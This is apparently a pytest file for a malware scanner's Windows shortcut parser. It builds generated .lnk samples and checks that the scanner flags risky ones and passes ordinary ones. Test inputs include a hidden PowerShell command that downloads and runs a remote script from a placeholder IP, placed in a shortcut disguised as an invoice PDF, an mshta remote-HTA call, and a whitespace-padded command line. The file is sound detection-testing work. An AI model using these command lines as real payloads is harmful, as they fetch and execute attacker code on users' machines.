"""Windows shortcuts (.lnk): what they start and with which command line. Generated samples only."""
import pytest

from zscan import lnk
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import build_lnk


@pytest.fixture(scope="module")
def scanner():
    s = Scanner(YaraEngine(community=False))
    s.own_hashes = frozenset()
    return s


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def test_parse_reads_target_args_and_icon():
    s = lnk.parse(build_lnk(r"C:\Windows\System32\cmd.exe", "/c echo hi", r"C:\x\doc.pdf", show=7))
    assert s.target.endswith("cmd.exe") and s.strings["args"] == "/c echo hi"
    assert s.strings["icon"].endswith("doc.pdf") and s.show == 7


def test_powershell_shortcut_is_flagged(scanner, tmp_path):
    data = build_lnk(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                     "-w hidden -c iwr http://203.0.113.4/p.ps1 | iex", r"C:\Users\Public\invoice.pdf", show=7)
    rep = scan(scanner, tmp_path, "Invoice.pdf.lnk", data)
    assert rep.file_type == "lnk"
    titles = [f.title for f in rep.findings]
    assert "Shortcut runs powershell with a risky command line (window minimised)" in titles
    assert "Shortcut to a command interpreter wears a document icon" in titles
    assert rep.verdict in ("suspicious", "malicious") and rep.score >= 35


def test_target_named_only_in_the_id_list(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "a.lnk", build_lnk(idlist_target="mshta.exe", args="http://203.0.113.4/x.hta"))
    assert any(f.title.startswith("Shortcut runs mshta") for f in rep.findings)


def test_whitespace_padded_command_line(scanner, tmp_path):
    args = " " * 300 + "/c calc"
    rep = scan(scanner, tmp_path, "b.lnk", build_lnk(r"C:\Windows\System32\cmd.exe", args))
    padded = [f for f in rep.findings if f.title.startswith("Shortcut hides")]
    assert padded and padded[0].severity == 4


@pytest.mark.parametrize("target,args", [
    (r"C:\Program Files\Mozilla Firefox\firefox.exe", "-private-window"),
    (r"C:\Windows\System32\notepad.exe", r"C:\notes.txt"),
    (r"C:\Windows\System32\cmd.exe", ""),          # a plain console shortcut
    # Start-menu entries that run a console with a setup script, as Visual Studio and Anaconda make.
    (r"C:\Windows\System32\cmd.exe", r'/k "C:\Program Files\Microsoft Visual Studio\2022\Community\Common7\Tools\VsDevCmd.bat"'),
    (r"C:\Windows\System32\rundll32.exe", "shell32.dll,Control_RunDLL desk.cpl"),
])
def test_ordinary_shortcuts_are_clean(scanner, tmp_path, target, args):
    rep = scan(scanner, tmp_path, "ok.lnk", build_lnk(target, args, unicode=False))
    assert rep.verdict == "clean", rep.findings


def test_truncated_shortcut_does_not_crash(scanner, tmp_path):
    data = build_lnk(r"C:\Windows\System32\cmd.exe", "/c echo hi")
    for cut in (0x4C, 0x50, 0x60, len(data) - 6):
        rep = scan(scanner, tmp_path, "cut.lnk", data[:cut])
        assert rep.error is None
